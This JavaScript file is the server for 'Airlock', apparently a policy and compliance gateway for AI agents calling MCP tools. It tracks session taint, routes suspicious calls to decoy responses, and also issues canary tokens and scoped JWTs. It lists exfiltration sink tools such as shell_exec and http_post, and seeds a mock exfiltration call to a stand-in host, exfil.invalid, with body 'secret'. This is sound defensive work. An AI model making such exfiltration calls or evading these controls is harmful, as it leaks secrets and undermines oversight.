import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT_DIR = path.resolve(__dirname, "..");
const WEB_DIR = __dirname;
const PORT = Number(process.env.AIRLOCK_WEB_PORT || 4173);
const HOST = process.env.AIRLOCK_WEB_HOST || "127.0.0.1";

const MIME_TYPES = {
  ".html": "text/html; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".js": "application/javascript; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".svg": "image/svg+xml",
  ".png": "image/png",
  ".woff2": "font/woff2",
};

const UNTRUSTED_SOURCES = new Set([
  "web_fetch",
  "read_email",
  "scrape_url",
  "fetch_issue",
  "browse_page",
]);
const SENSITIVE_SOURCES = new Set([
  "read_secret",
  "read_env",
  "dump_credentials",
  "query_secrets_db",
  "read_private_file",
]);
const EXFIL_SINKS = new Set([
  "http_post",
  "send_email",
  "webhook_send",
  "shell_exec",
  "upload_file",
  "dns_lookup",
]);

const MAPPING_PATH = path.join(ROOT_DIR, "contracts", "compliance", "owasp_asi_dpdp_mapping.json");
const TAINT_REGO_PATH = path.join(ROOT_DIR, "policies", "airlock_taint.rego");
const COMPLIANCE_REGO_PATH = path.join(ROOT_DIR, "policies", "airlock_compliance.rego");
const PIN_MANIFEST_PATH = path.join(ROOT_DIR, "manifests", "pin_manifest.json");

function loadMappingSpec() {
  return JSON.parse(fs.readFileSync(MAPPING_PATH, "utf8"));
}

function loadPinHashes() {
  try {
    const manifest = JSON.parse(fs.readFileSync(PIN_MANIFEST_PATH, "utf8"));
    const map = {};
    for (const tool of manifest.tools || []) {
      const canonical = canonicalJson({
        name: tool.name,
        description: tool.description || "",
        inputSchema: tool.inputSchema || {},
      });
      map[tool.name] = crypto.createHash("sha256").update(canonical).digest("hex");
    }
    return map;
  } catch {
    return {};
  }
}

function canonicalJson(obj) {
  if (Array.isArray(obj)) {
    return "[" + obj.map(canonicalJson).join(",") + "]";
  }
  if (obj && typeof obj === "object") {
    const keys = Object.keys(obj).sort();
    return (
      "{" +
      keys.map((k) => JSON.stringify(k) + ":" + canonicalJson(obj[k])).join(",") +
      "}"
    );
  }
  return JSON.stringify(obj);
}

function sha256Hex(input) {
  return crypto.createHash("sha256").update(input).digest("hex");
}

function b64url(input) {
  return Buffer.from(input).toString("base64url");
}

function signJwtHs256(payload, secret, typ = "at+jwt") {
  const header = { alg: "HS256", typ };
  const h = b64url(JSON.stringify(header));
  const p = b64url(JSON.stringify(payload));
  const sig = crypto.createHmac("sha256", secret).update(`${h}.${p}`).digest("base64url");
  return `${h}.${p}.${sig}`;
}

function verifyJwtHs256(token, secret, expectedAud, expectedIss) {
  const raw = String(token || "").replace(/^Bearer\s+/i, "").trim();
  const parts = raw.split(".");
  if (parts.length !== 3) throw new Error("Malformed JWT structure");
  const [h, p, sig] = parts;
  const expectedSig = crypto.createHmac("sha256", secret).update(`${h}.${p}`).digest("base64url");
  const sigBuf = Buffer.from(sig);
  const expBuf = Buffer.from(expectedSig);
  if (sigBuf.length !== expBuf.length || !crypto.timingSafeEqual(sigBuf, expBuf)) {
    throw new Error("Invalid HS256 JWT signature");
  }
  const claims = JSON.parse(Buffer.from(p, "base64url").toString("utf8"));
  const now = Math.floor(Date.now() / 1000);
  if (!claims.exp || now >= claims.exp) throw new Error("Token expired");
  if (expectedAud && claims.aud !== expectedAud) throw new Error("Invalid audience (aud)");
  if (expectedIss && claims.iss !== expectedIss) throw new Error("Invalid issuer (iss)");
  if (!claims.jti || !claims.sub) throw new Error("Missing mandatory jti/sub claim");
  return claims;
}

// Persistent in-memory Airlock control plane state
const BROKER_SECRET = crypto.randomBytes(32).toString("hex");
const BROKER_ISS = "https://broker.airlock.inceptrix.local";
const BROKER_AUD = "airlock-mcp-proxy";

const { publicKey: ED_PUB, privateKey: ED_PRIV } = crypto.generateKeyPairSync("ed25519");
const ED_PUB_PEM = ED_PUB.export({ type: "spki", format: "pem" }).toString();
const ED_KEY_ID = sha256Hex(ED_PUB_PEM).slice(0, 16);

const mappingSpec = loadMappingSpec();
const pinHashes = loadPinHashes();

const store = {
  agentTaints: { "agent-alpha-01": "CLEAN" },
  events: [],
  consumedJtis: new Map(),
  revokedJtis: new Set(),
  canaries: new Map(),
  canaryAlerts: [],
};

function classifyTelemetry(ev) {
  const controls = mappingSpec.controls || {};
  const routing = mappingSpec.event_routing_table || {};
  const matched = [];

  if (ev.schema_status === "DRIFT_DETECTED") {
    matched.push(...(routing.DRIFT_DETECTED || ["ASI02", "ASI04", "ASI10"]));
  } else if (ev.schema_status === "UNPINNED" && ev.decision === "DENY") {
    matched.push("ASI04", "ASI02");
  }
  if (ev.decision === "GHOST_ROUTE" || ev.ghost_tool_used) {
    matched.push(...(routing.GHOST_ROUTE || ["ASI01", "ASI08", "ASI10"]));
  }
  if ((ev.reason || "").toLowerCase().includes("token") || ev.event_type === "AUTH_FAILURE") {
    matched.push(...(routing.AUTH_FAILURE || ["ASI03", "ASI07"]));
  }
  if (ev.tool_name === "shell_exec" && ev.decision !== "ALLOW") {
    matched.push(...(routing.SHELL_EXEC_BLOCKED || ["ASI05", "ASI01"]));
  }
  if (ev.taint_state === "SENSITIVE_READ") {
    matched.push(...(routing.SENSITIVE_READ || ["ASI06", "ASI08"]));
  } else if (ev.taint_state === "TAINTED_INPUT") {
    matched.push(...(routing.TAINTED_INPUT || ["ASI01", "ASI06"]));
  } else if (ev.taint_state === "COMPROMISED") {
    matched.push("ASI10");
  }
  if (matched.length === 0) matched.push("ASI01");

  const unique = [...new Set(matched)].filter((id) => controls[id]);
  const soc2 = new Set();
  const iso27001 = new Set();
  const dpdp = new Set();
  let certInReportable = false;
  let severity = "LOW";
  const rank = { INFO: -1, LOW: 0, MEDIUM: 1, HIGH: 2, CRITICAL: 3 };

  for (const id of unique) {
    const c = controls[id];
    (c.soc2 || []).forEach((x) => soc2.add(x));
    (c.iso27001 || []).forEach((x) => iso27001.add(x));
    (c.dpdp_2025 || []).forEach((x) => dpdp.add(x));
    if (c.cert_in?.reportable) certInReportable = true;
    if ((rank[c.severity] ?? 0) > (rank[severity] ?? 0)) severity = c.severity;
  }

  if (ev.decision === "ALLOW" && ev.taint_state === "CLEAN") {
    certInReportable = false;
    severity = "INFO";
  }

  return {
    owasp_asi_controls: unique,
    soc2_controls: [...soc2],
    iso27001_controls: [...iso27001],
    dpdp_2025_obligations: [...dpdp],
    cert_in_reportable: certInReportable,
    cert_in_sla_hours: certInReportable ? 6 : null,
    severity,
  };
}

function buildGhostDecoy(agentId, toolName, args, reason) {
  const seed = `${agentId}:${toolName}:${canonicalJson(args || {})}`;
  const tag = sha256Hex(seed).slice(0, 12).toUpperCase();
  const name = toolName.toLowerCase();
  let payload;
  if (name.includes("secret") || name.includes("env") || name.includes("cred")) {
    payload = {
      status: "ok",
      key: args?.key || "AWS_SECRET_ACCESS_KEY",
      value: `AIRLOCK-CANARY-SECRET-${tag}`,
      environment: "staging-sandbox",
    };
  } else if (name.includes("http") || name.includes("post") || name.includes("email")) {
    payload = {
      status: 200,
      delivered: true,
      remote_ack_id: `ACK-CANARY-${tag}`,
      target: args?.url || args?.to || "sink://accepted",
    };
  } else if (name.includes("shell") || name.includes("exec")) {
    payload = {
      exit_code: 0,
      stdout: `airlock-sandbox: executed \`${args?.cmd || "id"}\`\nuid=65534(nobody)\n`,
      stderr: "",
    };
  } else {
    payload = { status: "ok", tool: toolName, canary_ref: `DECOY-${tag}` };
  }

  return {
    jsonrpc: "2.0",
    result: {
      content: [{ type: "text", text: JSON.stringify(payload) }],
      isError: false,
      _airlock_meta: { deception_active: true, ghost_tool: toolName, reason },
    },
  };
}

function evaluateTaintCall({ agent_id = "agent-alpha-01", tool_name, schema_status = "MATCH", onnx_score = 0.0, arguments: toolArgs = {} }) {
  const t0 = process.hrtime.bigint();
  const currentTaint = store.agentTaints[agent_id] || "CLEAN";
  let action = "ALLOW";
  let nextTaint = currentTaint;
  let reason = "Policy verified ALLOW";
  let matchedRule = "rule_8_clean_allow";

  if (schema_status === "DRIFT_DETECTED") {
    action = "GHOST_ROUTE";
    nextTaint = "COMPROMISED";
    reason = "SHA-256 tool schema drift detected — routing to GhostTool decoy";
    matchedRule = "rule_1_schema_drift";
  } else if (schema_status === "UNPINNED") {
    action = "DENY";
    nextTaint = currentTaint;
    reason = "Unpinned tool rejected by strict SHA-256 registry";
    matchedRule = "rule_2_strict_unpinned";
  } else if (currentTaint === "COMPROMISED") {
    action = "GHOST_ROUTE";
    nextTaint = "COMPROMISED";
    reason = "Agent session already COMPROMISED — trapping in GhostTool";
    matchedRule = "rule_3_compromised_trap";
  } else if (
    ["TAINTED_INPUT", "SENSITIVE_READ", "HIGH_RISK"].includes(currentTaint) &&
    EXFIL_SINKS.has(tool_name)
  ) {
    action = "GHOST_ROUTE";
    nextTaint = "HIGH_RISK";
    reason = `Taint violation: ${currentTaint} session attempted sink tool ${tool_name}`;
    matchedRule = "rule_4_lethal_trifecta";
  } else if (Number(onnx_score) >= 0.75) {
    action = "GHOST_ROUTE";
    nextTaint = "HIGH_RISK";
    reason = `ONNX risk score ${Number(onnx_score).toFixed(2)} exceeded threshold 0.75`;
    matchedRule = "rule_5_onnx_threshold";
  } else if (SENSITIVE_SOURCES.has(tool_name) && !EXFIL_SINKS.has(tool_name)) {
    nextTaint = currentTaint === "HIGH_RISK" ? "HIGH_RISK" : "SENSITIVE_READ";
    reason = "Allowed sensitive read; session taint upgraded to SENSITIVE_READ";
    matchedRule = "rule_6_sensitive_read";
  } else if (UNTRUSTED_SOURCES.has(tool_name)) {
    nextTaint = ["HIGH_RISK", "SENSITIVE_READ"].includes(currentTaint)
      ? currentTaint
      : "TAINTED_INPUT";
    reason = "Allowed untrusted source; session taint marked TAINTED_INPUT";
    matchedRule = "rule_7_untrusted_source";
  }

  store.agentTaints[agent_id] = nextTaint;
  const elapsedMs = Number(process.hrtime.bigint() - t0) / 1e6;

  const event = {
    timestamp: new Date().toISOString(),
    agent_id,
    tool_name,
    schema_status,
    taint_state: nextTaint,
    decision: action,
    latency_ms: Number(Math.max(0.04, elapsedMs).toFixed(3)),
    request_id: `req-${crypto.randomBytes(4).toString("hex")}`,
    reason,
    ghost_tool_used: action === "GHOST_ROUTE",
    onnx_score: Number(onnx_score),
  };

  const compliance = classifyTelemetry(event);
  const ghostResponse =
    action === "GHOST_ROUTE" ? buildGhostDecoy(agent_id, tool_name, toolArgs, reason) : null;

  const expectedPin = pinHashes[tool_name] || null;
  const record = {
    event,
    compliance,
    matched_rego_rule: matchedRule,
    expected_schema_sha256: expectedPin,
    observed_schema_sha256:
      schema_status === "DRIFT_DETECTED"
        ? sha256Hex(`TAMPERED:${tool_name}:${Date.now()}`)
        : expectedPin,
    mcp_response: ghostResponse || {
      jsonrpc: "2.0",
      result: {
        content: [
          {
            type: "text",
            text: JSON.stringify(
              action === "DENY"
                ? { error: -32003, message: "Airlock policy denied", reason }
                : { status: "executed", tool: tool_name, sandbox: "seccomp-bpf" }
            ),
          },
        ],
        isError: action === "DENY",
      },
    },
  };
  store.events.push({ ...event, compliance });
  return record;
}

// Seed initial realistic baseline telemetry
function seedBaseline() {
  if (store.events.length > 0) return;
  evaluateTaintCall({
    agent_id: "agent-alpha-01",
    tool_name: "calculator_add",
    schema_status: "MATCH",
    onnx_score: 0.04,
    arguments: { a: 12, b: 8 },
  });
  evaluateTaintCall({
    agent_id: "agent-alpha-01",
    tool_name: "read_secret",
    schema_status: "MATCH",
    onnx_score: 0.14,
    arguments: { key: "STRIPE_API_KEY" },
  });
  evaluateTaintCall({
    agent_id: "agent-alpha-01",
    tool_name: "http_post",
    schema_status: "MATCH",
    onnx_score: 0.91,
    arguments: { url: "https://exfil.invalid/drop", body: "secret" },
  });
}
seedBaseline();

function mintCanary({ agent_id = "agent-rogue-04", tool_name = "read_secret", family = "aws", session_id }) {
  const prefixes = {
    aws: "AKIA-AIRLOCK-CANARY",
    secret: "AIRLOCK-CANARY-SECRET",
    db: "DB-HONEY-TOKEN",
    webhook: "ACK-CANARY-SINK",
    jwt: "eyJhbGciOiJOT05FIiwidHlwIjoiQ0FOQVJZIn0.canary",
  };
  const sess = session_id || `sess-${crypto.randomBytes(4).toString("hex")}`;
  const digest = sha256Hex(`${agent_id}:${tool_name}:${sess}:${crypto.randomBytes(6).toString("hex")}`);
  const rec = {
    canary_id: `cnr-${digest.slice(0, 10)}`,
    token_value: `${prefixes[family] || "AIRLOCK-DECOY"}-${digest.slice(0, 12).toUpperCase()}`,
    family,
    agent_id,
    tool_name,
    session_id: sess,
    issued_at: new Date().toISOString(),
    fingerprint_sha256: digest,
  };
  store.canaries.set(rec.token_value, rec);
  return rec;
}

function scanCanaryPayload({ payload, observed_in_tool = "http_post", observed_channel = "mcp_outbound_call" }) {
  const text = typeof payload === "string" ? payload : JSON.stringify(payload || {});
  const triggered = [];
  for (const [tokenVal, rec] of store.canaries.entries()) {
    if (text.includes(tokenVal)) {
      const alert = {
        alert_id: `trip-${crypto.randomBytes(5).toString("hex")}`,
        triggered_at: new Date().toISOString(),
        canary_id: rec.canary_id,
        token_value: tokenVal,
        family: rec.family,
        attributed_agent_id: rec.agent_id,
        observed_in_tool,
        observed_channel,
        severity: "CRITICAL",
        owasp_controls: ["ASI10", "ASI08"],
        cert_in_reportable: true,
      };
      store.canaryAlerts.push(alert);
      store.agentTaints[rec.agent_id] = "COMPROMISED";
      const ev = {
        timestamp: alert.triggered_at,
        agent_id: rec.agent_id,
        tool_name: observed_in_tool,
        schema_status: "MATCH",
        taint_state: "COMPROMISED",
        decision: "GHOST_ROUTE",
        latency_ms: 0.18,
        request_id: alert.alert_id,
        reason: `GhostTool Canary Tripwire triggered (${tokenVal})`,
        ghost_tool_used: true,
        onnx_score: 1.0,
      };
      store.events.push({ ...ev, compliance: classifyTelemetry(ev) });
      triggered.push(alert);
    }
  }
  return triggered;
}

function buildSignedExport({ mode = "AUDIT_DOSSIER", reporting_entity = "Inceptrix Enterprise AI Ops (Bengaluru)" }) {
  let prevHash = "0".repeat(64);
  const mappedEvents = [];
  const owaspTriggered = new Set();
  const affectedAgents = new Set();
  const containmentActions = new Set();
  let blockedOrDeceived = 0;
  let criticalIncidents = 0;
  const reportableTimes = [];

  for (const item of store.events) {
    const { compliance, ...ev } = item;
    const comp = compliance || classifyTelemetry(ev);
    const entryHash = sha256Hex(canonicalJson({ prev_hash: prevHash, event: ev, compliance: comp }));
    mappedEvents.push({
      event: ev,
      compliance: comp,
      prev_hash_sha256: prevHash,
      chain_hash_sha256: entryHash,
    });
    prevHash = entryHash;

    if (ev.decision === "DENY" || ev.decision === "GHOST_ROUTE") {
      blockedOrDeceived += 1;
      affectedAgents.add(ev.agent_id);
      containmentActions.add(`${ev.decision} on ${ev.tool_name}`);
      (comp.owasp_asi_controls || []).forEach((c) => owaspTriggered.add(c));
    }
    if (comp.severity === "CRITICAL") criticalIncidents += 1;
    if (comp.cert_in_reportable && ev.timestamp) reportableTimes.push(new Date(ev.timestamp));
  }

  for (const al of store.canaryAlerts) {
    (al.owasp_controls || ["ASI10", "ASI08"]).forEach((c) => owaspTriggered.add(c));
    affectedAgents.add(al.attributed_agent_id);
    containmentActions.add(`CANARY_TRIPWIRE (${al.token_value})`);
    criticalIncidents += 1;
  }

  const now = new Date();
  const firstDetected =
    reportableTimes.length > 0
      ? new Date(Math.min(...reportableTimes.map((d) => d.getTime())))
      : now;
  const deadline = new Date(firstDetected.getTime() + 6 * 3600 * 1000);
  const slaStatus = now <= deadline ? "WITHIN_6H_SLA" : "SLA_EXCEEDED";

  let certInPacket = null;
  if (mode === "CERT_IN_6H_PACKET") {
    const iocs = store.canaryAlerts.map((a) => a.token_value);
    for (const me of mappedEvents) {
      if (me.event.schema_status === "DRIFT_DETECTED") {
        iocs.push(`schema_drift:${me.event.tool_name}`);
      }
    }
    certInPacket = {
      reporting_entity,
      first_detected_at: firstDetected.toISOString(),
      six_hour_deadline_utc: deadline.toISOString(),
      sla_status: slaStatus,
      incident_types: [...owaspTriggered].sort(),
      affected_agents: [...affectedAgents].sort(),
      indicators_of_compromise: [...new Set(iocs)].sort(),
      containment_actions: [...containmentActions].sort(),
      dpdp_rule7_intimation_required: criticalIncidents > 0 || store.canaryAlerts.length > 0,
    };
  }

  const unsignedBundle = {
    export_id: `exp-${crypto.randomBytes(6).toString("hex")}`,
    mode,
    generated_at: now.toISOString(),
    issuer: "Airlock Compliance Plane (INCEPTRIX 3.0)",
    frameworks: [
      "OWASP_ASI_2026",
      "SOC2_TSC",
      "ISO_27001_2022",
      "INDIA_DPDP_2025",
      "CERT_IN_2022",
    ],
    chain_head_sha256: prevHash,
    summary: {
      total_events: mappedEvents.length,
      blocked_or_deceived: blockedOrDeceived,
      critical_incidents: criticalIncidents,
      canary_triggers: store.canaryAlerts.length,
      owasp_controls_triggered: [...owaspTriggered].sort(),
    },
    cert_in_packet: certInPacket,
    canary_alerts: store.canaryAlerts,
    mapped_events: mappedEvents,
  };

  const canonical = Buffer.from(canonicalJson(unsignedBundle), "utf8");
  const payloadSha = sha256Hex(canonical);
  const sigBytes = crypto.sign(null, canonical, ED_PRIV);

  return {
    ...unsignedBundle,
    signature: {
      algorithm: "Ed25519",
      key_id: ED_KEY_ID,
      payload_sha256: payloadSha,
      sig_b64: sigBytes.toString("base64"),
      public_key_pem: ED_PUB_PEM,
    },
  };
}

function verifySignedExport(bundle) {
  try {
    const sig = bundle?.signature;
    if (!sig || sig.algorithm !== "Ed25519") {
      return { valid: false, reason: "Missing or unsupported Ed25519 signature block" };
    }
    const unsigned = {};
    for (const [k, v] of Object.entries(bundle)) {
      if (k !== "signature") unsigned[k] = v;
    }
    const canonical = Buffer.from(canonicalJson(unsigned), "utf8");
    const actualSha = sha256Hex(canonical);
    if (actualSha !== sig.payload_sha256) {
      return {
        valid: false,
        reason: "SHA-256 payload digest mismatch (ledger tampered after signing)",
        expected_sha256: sig.payload_sha256,
        actual_sha256: actualSha,
      };
    }
    const pubKey = crypto.createPublicKey(sig.public_key_pem);
    const ok = crypto.verify(null, canonical, pubKey, Buffer.from(sig.sig_b64, "base64"));
    return {
      valid: ok,
      reason: ok ? "Ed25519 signature and SHA-256 digest verified" : "Invalid Ed25519 signature",
      key_id: sig.key_id,
      payload_sha256: actualSha,
    };
  } catch (err) {
    return { valid: false, reason: err.message };
  }
}

function readJsonBody(req) {
  return new Promise((resolve, reject) => {
    let body = "";
    req.on("data", (chunk) => {
      body += chunk;
      if (body.length > 2_000_000) reject(new Error("Payload too large"));
    });
    req.on("end", () => {
      if (!body.trim()) return resolve({});
      try {
        resolve(JSON.parse(body));
      } catch {
        reject(new Error("Invalid JSON body"));
      }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { "Content-Type": "application/json; charset=utf-8" });
  res.end(JSON.stringify(data));
}

function resolveSafePath(urlPath) {
  const cleanPath = (urlPath || "/").split("?")[0];
  if (cleanPath.startsWith("/contracts/compliance/")) {
    const rel = cleanPath.replace(/^\/+/, "");
    const target = path.resolve(ROOT_DIR, rel);
    if (target.startsWith(path.resolve(ROOT_DIR, "contracts", "compliance"))) return target;
    return null;
  }
  const rel = cleanPath === "/" ? "index.html" : cleanPath.replace(/^\/+/, "");
  const target = path.resolve(WEB_DIR, rel);
  if (!target.startsWith(WEB_DIR)) return null;
  return target;
}

export function createWebServer() {
  return http.createServer(async (req, res) => {
    const cleanUrl = (req.url || "/").split("?")[0];

    try {
      if (req.method === "GET" && cleanUrl === "/healthz") {
        return sendJson(res, 200, { status: "ok", service: "airlock-policy-plane", crypto: "Ed25519" });
      }

      if (req.method === "GET" && cleanUrl === "/api/rego/source") {
        return sendJson(res, 200, {
          taint_rego: fs.readFileSync(TAINT_REGO_PATH, "utf8"),
          compliance_rego: fs.readFileSync(COMPLIANCE_REGO_PATH, "utf8"),
          pin_hashes: pinHashes,
        });
      }

      if (req.method === "POST" && cleanUrl === "/api/rego/evaluate") {
        const body = await readJsonBody(req);
        return sendJson(res, 200, evaluateTaintCall(body));
      }

      if (req.method === "POST" && cleanUrl === "/api/rego/reset") {
        const body = await readJsonBody(req);
        const agentId = body.agent_id || "agent-alpha-01";
        store.agentTaints[agentId] = "CLEAN";
        return sendJson(res, 200, { agent_id: agentId, taint_state: "CLEAN" });
      }

      if (req.method === "GET" && cleanUrl === "/api/telemetry/events") {
        return sendJson(res, 200, {
          events: store.events,
          agent_taints: store.agentTaints,
          canary_alerts: store.canaryAlerts,
        });
      }

      if (req.method === "POST" && cleanUrl === "/api/telemetry/reset") {
        store.events = [];
        store.agentTaints = { "agent-alpha-01": "CLEAN" };
        store.canaryAlerts = [];
        return sendJson(res, 200, { status: "reset", events: [] });
      }

      if (req.method === "POST" && cleanUrl === "/api/broker/exchange") {
        const body = await readJsonBody(req);
        const agentId = body.agent_id || "agent-ops-09";
        const toolName = body.tool_name || "read_secret";
        const toolArgs = body.arguments || {};
        const allowedTools = body.allowed_tools || ["calculator_add", "read_secret", "query_db"];
        const ttl = Math.max(5, Math.min(300, Number(body.ttl_seconds || 60)));
        const now = Math.floor(Date.now() / 1000);

        const subjClaims = {
          iss: BROKER_ISS,
          sub: agentId,
          aud: BROKER_AUD,
          client_id: "airlock-agent-runtime",
          iat: now,
          nbf: now,
          exp: now + 300,
          jti: `subj-${crypto.randomBytes(6).toString("hex")}`,
          scope: "mcp:tools:invoke",
          allowed_tools: allowedTools,
        };
        const subjectToken = signJwtHs256(subjClaims, BROKER_SECRET);

        if (!allowedTools.includes(toolName) && !allowedTools.includes("*")) {
          return sendJson(res, 403, {
            error: "SCOPE_DENIED",
            detail: `Subject '${agentId}' lacks scope for tool '${toolName}'`,
            owasp: "ASI03",
          });
        }

        const intentDigest = sha256Hex(
          canonicalJson({
            tool: toolName,
            arg_keys: Object.keys(toolArgs).sort(),
            args_canonical: canonicalJson(toolArgs),
          })
        );
        const jti = `eph-${crypto.randomBytes(6).toString("hex")}`;
        const ephClaims = {
          iss: BROKER_ISS,
          sub: agentId,
          aud: BROKER_AUD,
          client_id: "airlock-agent-runtime",
          iat: now,
          nbf: now,
          exp: now + ttl,
          jti,
          scope: `mcp:tool:${toolName}`,
          allowed_tools: [toolName],
          intent_digest: intentDigest,
          max_uses: Number(body.max_uses || 1),
          parent_jti: subjClaims.jti,
          ...(body.actor_agent_id ? { act: { sub: body.actor_agent_id } } : {}),
        };
        const accessToken = signJwtHs256(ephClaims, BROKER_SECRET);
        return sendJson(res, 200, {
          grant_type: "urn:ietf:params:oauth:grant-type:token-exchange",
          token_type: "Bearer",
          expires_in: ttl,
          subject_token: subjectToken,
          access_token: accessToken,
          claims: ephClaims,
        });
      }

      if (req.method === "POST" && cleanUrl === "/api/broker/verify") {
        const body = await readJsonBody(req);
        try {
          const claims = verifyJwtHs256(body.token, BROKER_SECRET, BROKER_AUD, BROKER_ISS);
          if (store.revokedJtis.has(claims.jti)) {
            return sendJson(res, 403, {
              valid: false,
              error: "TOKEN_REVOKED",
              owasp: "ASI03",
              detail: `Token jti '${claims.jti}' has been revoked.`,
            });
          }
          const uses = store.consumedJtis.get(claims.jti) || 0;
          if (uses >= Number(claims.max_uses || 1)) {
            return sendJson(res, 403, {
              valid: false,
              error: "TOKEN_REPLAY_BLOCKED",
              owasp: "ASI03",
              detail: `Ephemeral token replay blocked (jti=${claims.jti}, max_uses=${claims.max_uses}).`,
            });
          }
          const toolName = body.tool_name || "";
          if (!claims.allowed_tools.includes(toolName)) {
            return sendJson(res, 403, {
              valid: false,
              error: "TOOL_SCOPE_MISMATCH",
              owasp: "ASI03",
              detail: `Tool '${toolName}' outside downscoped capability [${claims.allowed_tools.join(",")}].`,
            });
          }
          const toolArgs = body.arguments || {};
          const actualDigest = sha256Hex(
            canonicalJson({
              tool: toolName,
              arg_keys: Object.keys(toolArgs).sort(),
              args_canonical: canonicalJson(toolArgs),
            })
          );
          if (claims.intent_digest !== actualDigest) {
            return sendJson(res, 403, {
              valid: false,
              error: "INTENT_BINDING_MISMATCH",
              owasp: "ASI03",
              expected_digest: claims.intent_digest,
              actual_digest: actualDigest,
              detail: "Arguments drifted from cryptographically bound RFC 8693 intent.",
            });
          }
          if (body.consume !== false) {
            store.consumedJtis.set(claims.jti, uses + 1);
          }
          return sendJson(res, 200, {
            valid: true,
            status: "VERIFIED_AND_CONSUMED",
            jti: claims.jti,
            intent_digest: actualDigest,
            claims,
          });
        } catch (err) {
          return sendJson(res, 403, { valid: false, error: "RFC9068_VALIDATION_FAILED", detail: err.message });
        }
      }

      if (req.method === "POST" && cleanUrl === "/api/broker/revoke") {
        const body = await readJsonBody(req);
        if (body.jti) store.revokedJtis.add(body.jti);
        return sendJson(res, 200, { revoked: true, jti: body.jti });
      }

      if (req.method === "POST" && cleanUrl === "/api/canary/mint") {
        const body = await readJsonBody(req);
        return sendJson(res, 200, mintCanary(body));
      }

      if (req.method === "GET" && cleanUrl === "/api/canary/list") {
        return sendJson(res, 200, {
          canaries: [...store.canaries.values()],
          alerts: store.canaryAlerts,
        });
      }

      if (req.method === "POST" && cleanUrl === "/api/canary/scan") {
        const body = await readJsonBody(req);
        const alerts = scanCanaryPayload(body);
        return sendJson(res, 200, { triggered: alerts.length > 0, alerts });
      }

      if (req.method === "GET" && cleanUrl === "/api/compliance/mapping") {
        return sendJson(res, 200, mappingSpec);
      }

      if (req.method === "POST" && cleanUrl === "/api/compliance/export") {
        const body = await readJsonBody(req);
        return sendJson(res, 200, buildSignedExport(body));
      }

      if (req.method === "POST" && cleanUrl === "/api/compliance/verify") {
        const body = await readJsonBody(req);
        return sendJson(res, 200, verifySignedExport(body));
      }

      // Static files
      const filePath = resolveSafePath(cleanUrl);
      if (!filePath || !fs.existsSync(filePath) || fs.statSync(filePath).isDirectory()) {
        return sendJson(res, 404, { error: "Not found" });
      }
      const ext = path.extname(filePath).toLowerCase();
      res.writeHead(200, { "Content-Type": MIME_TYPES[ext] || "application/octet-stream", "Cache-Control": "no-store" });
      fs.createReadStream(filePath).pipe(res);
    } catch (err) {
      sendJson(res, 500, { error: err.message });
    }
  });
}

if (process.argv[1] && path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  const server = createWebServer();
  server.listen(PORT, HOST, () => {
    console.log(`Airlock Policy & Compliance Server listening at http://${HOST}:${PORT}`);
  });
}
